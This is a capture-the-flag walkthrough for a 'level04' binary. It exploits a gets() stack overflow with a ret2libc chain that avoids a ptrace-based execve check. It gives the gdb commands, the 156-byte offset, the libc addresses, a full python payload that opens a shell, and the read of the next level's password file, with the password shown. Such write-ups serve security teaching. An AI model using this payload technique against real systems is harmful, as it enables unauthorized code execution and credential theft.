========================== LEVEL04 WALKTHROUGH ==========================

The exploit can be summarized in four ideas:

1. gets() allows us to overflow the stack and overwrite the saved return address.

2. We determine that the saved return address is located 156 bytes after the start of the input buffer.

3. Instead of executing injected code, we reuse existing libc functions (ret2libc). 
This avoids relying on our own shellcode, which would be detected by the program''s ptrace-based execve monitoring.

4. We overwrite the stack so that, when main() returns, execution is redirected to:

    system("/bin/sh");
    exit();

After system() finishes, execution returns to exit() instead of crashing, allowing the program to terminate cleanly.

----------------- Details -----------------

## 1) Reverse Engineering

The vulnerable code is located in the child process:

    char buffer[128];
    gets(buffer);

gets() performs no bounds checking, which means we can write past the end of
the buffer and overwrite data stored higher on the stack, including the saved
return address.

The parent process monitors the child with ptrace():

    ptrace(PTRACE_PEEKUSER, pid, 44, 0);

and checks whether the child attempts to execute syscall number 11:

    if (ptrace_result == 11)
        kill(pid, SIGKILL);

On 32-bit Linux, syscall 11 corresponds to execve().

Therefore, a classic "/bin/sh" shellcode is not a reliable solution because
the parent detects the execve syscall and kills the child.

--------------------------------------------------------------------------

## 2) Following the Child Process

Since the program calls fork(), the vulnerable code executes in the child.

To debug the correct process:

    (gdb) set follow-fork-mode child

This makes GDB follow the child instead of the parent.

### * When this mode is active:

The child process becomes the active debugging target, allowing you to step through and inspect its execution.

The parent process is automatically suspended (held in a stopped state) while the child is being debugged. 

--------------------------------------------------------------------------

## 3) Finding the Offset

We first verify that the overflow reaches the saved return address.

    (gdb) run
    AAAAAAAAAAAAAAAAAAAAA...

Result:

    Program received signal SIGSEGV
    0x41414141 in ?? ()

The crash occurs because the saved return address was overwritten with 'A'.

We then place a unique marker:

    "A" * 156 + "BBBB"

Result:

    EIP = 0x42424242

Since 0x42424242 corresponds to "BBBB", we know that:

    Offset to EIP = 156 bytes

--------------------------------------------------------------------------

## 4) Ret2libc Strategy

Instead of jumping to shellcode, we reuse functions already present in libc.

The payload is arranged as follows:

        Higher memory addresses
        +-----------------------------+
        | "/bin/sh" address           |  <-- 1st argument to system()
        +-----------------------------+
        | exit() address              |  <-- Return address after system()
        +-----------------------------+
        | system() address            |  <-- Overwritten saved return address (EIP)
        +-----------------------------+
        | "A" * 156                   |  <-- Buffer overflow padding
        +-----------------------------+
        Lower memory addresses

When main() returns:

    EIP = system

system() uses the next value on the stack as its return address:

    exit

and its first argument:

    "/bin/sh"

This effectively executes:

    system("/bin/sh");
    exit();

--------------------------------------------------------------------------

## 5) Finding the Required Addresses

Break before gets():

    (gdb) b *0x08048757
    (gdb) run

Obtain system():

    (gdb) p system

    0xf7e6aed0

Obtain exit():

    (gdb) p exit

    0xf7e5eb70

displays the memory map of the running process
```plaintext
(gdb) info proc mappings
process 2194
Mapped address spaces:

        Start Addr   End Addr       Size     Offset objfile
         0x8048000  0x8049000     0x1000        0x0 /home/users/level04/level04
         0x8049000  0x804a000     0x1000        0x0 /home/users/level04/level04
         0x804a000  0x804b000     0x1000     0x1000 /home/users/level04/level04
        0xf7e2b000 0xf7e2c000     0x1000        0x0 
        0xf7e2c000 0xf7fcc000   0x1a0000        0x0 /lib32/libc-2.15.so
        0xf7fcc000 0xf7fcd000     0x1000   0x1a0000 /lib32/libc-2.15.so
        0xf7fcd000 0xf7fcf000     0x2000   0x1a0000 /lib32/libc-2.15.so
        0xf7fcf000 0xf7fd0000     0x1000   0x1a2000 /lib32/libc-2.15.so
        0xf7fd0000 0xf7fd4000     0x4000        0x0 
        0xf7fd8000 0xf7fda000     0x2000        0x0 
        0xf7fda000 0xf7fdb000     0x1000        0x0 
        0xf7fdb000 0xf7fdc000     0x1000        0x0 [vdso]
        0xf7fdc000 0xf7ffc000    0x20000        0x0 /lib32/ld-2.15.so
        0xf7ffc000 0xf7ffd000     0x1000    0x1f000 /lib32/ld-2.15.so
        0xf7ffd000 0xf7ffe000     0x1000    0x20000 /lib32/ld-2.15.so
        0xfffdd000 0xffffe000    0x21000        0x0 [stack]
```
Find "/bin/sh" inside libc:

    (gdb) find 0xf7e2c000, 0xf7fcc000, "/bin/sh"

    0xf7f897ec

--------------------------------------------------------------------------

## 6) Building the Payload

Payload structure:

    "A" * 156
    + system
    + exit
    + "/bin/sh"

Little-endian addresses:

    system  = \xd0\xae\xe6\xf7
    exit    = \x70\xeb\xe5\xf7
    /bin/sh = \xec\x97\xf8\xf7

Final payload:

    (python -c 'print "A"*156 + "\xd0\xae\xe6\xf7" + "\x70\xeb\xe5\xf7" + "\xec\x97\xf8\xf7"'; cat) | ./level04

The trailing "; cat" keeps stdin open so we can interact with the spawned shell.

--------------------------------------------------------------------------

## 7) Retrieve the Password

Once the shell is available:

    cat /home/users/level05/.pass

Output:

    3v8QLcN5SAhPaZZfEasfmXdwyR59ktDEMAwHF3aN